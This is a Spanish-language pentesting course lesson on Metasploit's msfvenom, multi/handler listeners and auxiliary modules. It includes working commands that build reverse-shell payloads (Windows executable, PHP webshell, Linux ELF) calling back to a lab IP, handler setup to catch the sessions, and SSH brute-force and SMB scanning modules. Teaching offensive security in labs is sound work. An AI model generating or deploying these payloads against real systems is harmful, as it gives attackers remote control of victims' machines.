# 🧪 msfvenom y módulos auxiliares

<img src="../0-assets/04-msfvenom.svg" alt="msfvenom" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Generar payloads independientes con msfvenom
- Recibir conexiones con multi/handler
- Usar módulos auxiliares
- Integrar Metasploit con el resto del arsenal

---

## 📚 msfvenom: payloads a la carta

**msfvenom** genera payloads como **archivos independientes** para entregarlos fuera de un exploit de Metasploit: una webshell subida (semana 09), un ejecutable, un documento.

```bash
# Listar payloads y formatos
msfvenom -l payloads
msfvenom -l formats

# Ejecutable Windows con reverse Meterpreter
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f exe -o shell.exe

# Reverse shell en PHP (para una webshell)
msfvenom -p php/reverse_php LHOST=192.168.56.1 LPORT=4444 -f raw -o shell.php

# ELF para Linux
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f elf -o shell.elf
```

Opciones: `-p` payload, `LHOST/LPORT`, `-f` formato, `-o` salida, `-e` encoder, `-i` iteraciones.

---

## 📡 Recibir la conexión: multi/handler

Si entregas un payload con msfvenom, necesitas **escuchar** su conexión de vuelta:

```
msf6 > use exploit/multi/handler
msf6 > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 > set LHOST 192.168.56.1
msf6 > set LPORT 4444
msf6 > exploit -j          # -j = en segundo plano
```

Cuando la víctima ejecuta tu `shell.exe`, la sesión aparece en tu handler.

---

## 🧰 Módulos auxiliares

Los **auxiliary** no explotan, pero apoyan todo el proceso:

| Auxiliary | Uso |
| --- | --- |
| `scanner/portscan/tcp` | Escaneo de puertos |
| `scanner/smb/smb_version` | Versión de SMB |
| `scanner/ssh/ssh_login` | Fuerza bruta de SSH |
| `scanner/http/dir_scanner` | Enumeración de directorios |
| `gather/...` | Recolección de información |

```
msf6 > use auxiliary/scanner/smb/smb_version
msf6 > set RHOSTS 192.168.56.0/24
msf6 > run
```

---

## 🔗 Integración con el arsenal

Metasploit no trabaja solo:

- **nmap** → `db_nmap` o `db_import` del XML.
- **searchsploit** → encuentra el exploit; `search` en msf lo localiza como módulo.
- **hashcat/John** → crackear los hashes de `hashdump` (semana 15).
- **Burp/ffuf** → la parte web; Metasploit, la de sistemas.

> 💡 Un buen pentester combina: enumera con unas herramientas, explota con otra, documenta con todas.

---

## ✅ Comprueba que entendiste

1. ¿Para qué sirve msfvenom frente a un exploit de Metasploit?
2. ¿Qué hace multi/handler y cuándo lo necesitas?
3. Nombra dos módulos auxiliares y su uso.

[← Payloads y Meterpreter](03-payloads-meterpreter.md) · [Ejercicios →](../2-ejercicios/01-msfconsole.md)